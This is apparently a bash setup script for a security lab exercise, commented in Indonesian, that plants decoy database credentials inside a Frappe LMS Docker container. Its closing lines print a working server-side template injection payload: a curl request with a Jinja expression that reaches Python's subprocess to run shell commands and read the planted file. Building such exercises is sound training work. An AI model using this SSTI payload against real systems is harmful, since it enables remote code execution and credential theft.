#!/bin/bash
# Jalankan di LMS VM (10.10.0.10) sebagai vm1
# Plant credential DB VM agar bisa diharvest saat RCE via SSTI
# PENTING: RCE berjalan di dalam container lms-frappe-1, bukan di host VM
# Sehingga credential file harus ada di dalam container

DB_VM_IP="10.10.0.3"
CONTAINER="lms-frappe-1"

echo "[*] Planting credential file di dalam container ${CONTAINER}..."

# Plant di dalam container — ini yang bisa diakses via SSTI RCE
docker exec "${CONTAINER}" bash -c "cat > /home/frappe/app-config.json << 'INNEREOF'
{
  \"app_name\": \"SkyLearn\",
  \"version\": \"2.1.0\",
  \"environment\": \"production\",
  \"database\": {
    \"primary\": {
      \"host\": \"${DB_VM_IP}\",
      \"port\": 5432,
      \"name\": \"skylearn_corp\",
      \"username\": \"skylearn_app\",
      \"password\": \"SkyL3arn@ppP4ss\",
      \"engine\": \"postgresql\"
    },
    \"backup_db\": {
      \"host\": \"${DB_VM_IP}\",
      \"port\": 5432,
      \"name\": \"skylearn_corp\",
      \"username\": \"skylearn_app\",
      \"password\": \"SkyL3arn@ppP4ss\",
      \"engine\": \"postgresql\"
    }
  },
  \"redis\": {
    \"host\": \"localhost\",
    \"port\": 6379
  },
  \"secret_key\": \"sk-prod-BSSNlab2026-veryS3cr3t!\",
  \"debug\": false
}
INNEREOF"

docker exec "${CONTAINER}" chmod 644 /home/frappe/app-config.json

echo "[+] Credential DB VM sudah di-plant di dalam container:"
echo "    Container : ${CONTAINER}"
echo "    Path      : /home/frappe/app-config.json"
echo ""
echo "[+] Attacker harvest via SSTI RCE:"
echo "    curl -s -X POST http://10.10.0.10/api/method/lms.api.render_preview \\"
echo "      --data-urlencode 'template={{\"\".__class__.__mro__[1].__subclasses__()[513](\"cat /home/frappe/app-config.json\",shell=True,stdout=-1).communicate()[0].decode()}}'"
